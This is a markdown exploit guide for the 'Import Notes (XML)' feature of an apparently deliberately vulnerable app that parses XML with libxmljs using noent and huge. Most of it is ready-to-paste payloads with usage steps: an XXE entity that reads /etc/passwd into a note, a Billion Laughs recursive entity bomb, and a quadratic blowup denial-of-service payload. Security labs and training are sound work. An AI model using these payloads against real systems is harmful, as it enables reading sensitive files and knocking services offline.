# Exploiting XML Vulnerabilities (DoS & XXE)

This guide demonstrates how to exploit the XML External Entity (XXE) and XML Bomb vulnerabilities in the "Import Notes (XML)" feature.

## Vulnerability Overview

The application uses `libxmljs` to parse uploaded XML. The configuration `noent: true` (Entity Substitution) and `huge: true` (Relaxed Limits) makes it vulnerable to:
1.  **XXE (XML External Entity)**: Reading local files or SSRF.
2.  **XML Bomb (DoS)**: Resource exhaustion via entity expansion.

**Note:** Some modern environments might detect and block recursive entity loops ("Billion Laughs") even with `noent: true`. If the standard bomb fails with "Detected an entity reference loop", try the **XXE** payload (which confirms the vulnerability) or **Quadratic Blowup**.

## Exploit 1: XXE (File Disclosure) - *Recommended*

This attack reads a local file (e.g., `/etc/passwd`) and includes it in the note body. This confirms `noent: true` is active.

### Payload
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ 
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///etc/passwd" >
]>
<notes>
  <note>
    <name>Hacked Note</name>
    <body>&xxe;</body>
    <type>secret</type>
  </note>
</notes>
```

### Steps
1.  Navigate to **Notes Area** -> **Import Notes (XML)**.
2.  Paste the payload.
3.  Click **Import**.
4.  **Result**: A new note "Hacked Note" is created. Its body contains the file content. Check your notes list.

---

## Exploit 2: XML Bomb (Denial of Service)

### A. Billion Laughs (Recursive)
*May be blocked by library safeguards.*

```xml
<?xml version="1.0"?>
<!DOCTYPE lolz [
 <!ENTITY lol "lol">
 <!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">
 <!ENTITY lol2 "&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;&lol1;">
 <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">
 <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">
 <!ENTITY lol5 "&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;&lol4;">
 <!ENTITY lol6 "&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;&lol5;">
 <!ENTITY lol7 "&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;&lol6;">
 <!ENTITY lol8 "&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;&lol7;">
 <!ENTITY lol9 "&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;&lol8;">
]>
<notes>
  <note>
    <name>DoS Attack</name>
    <body>&lol9;</body>
    <type>secret</type>
  </note>
</notes>
```

### B. Quadratic Blowup (Non-Recursive)
*Effective if recursive bombs are blocked. Uses a large entity repeated many times to consume memory.*

```xml
<?xml version="1.0"?>
<!DOCTYPE bomb [
<!ENTITY a "AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA">
]>
<notes>
  <note>
    <name>Quadratic DoS</name>
    <!-- Reference &a; thousands of times to expand size linearly but effectively -->
    <body>&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;&a;</body>
    <type>secret</type>
  </note>
</notes>
```
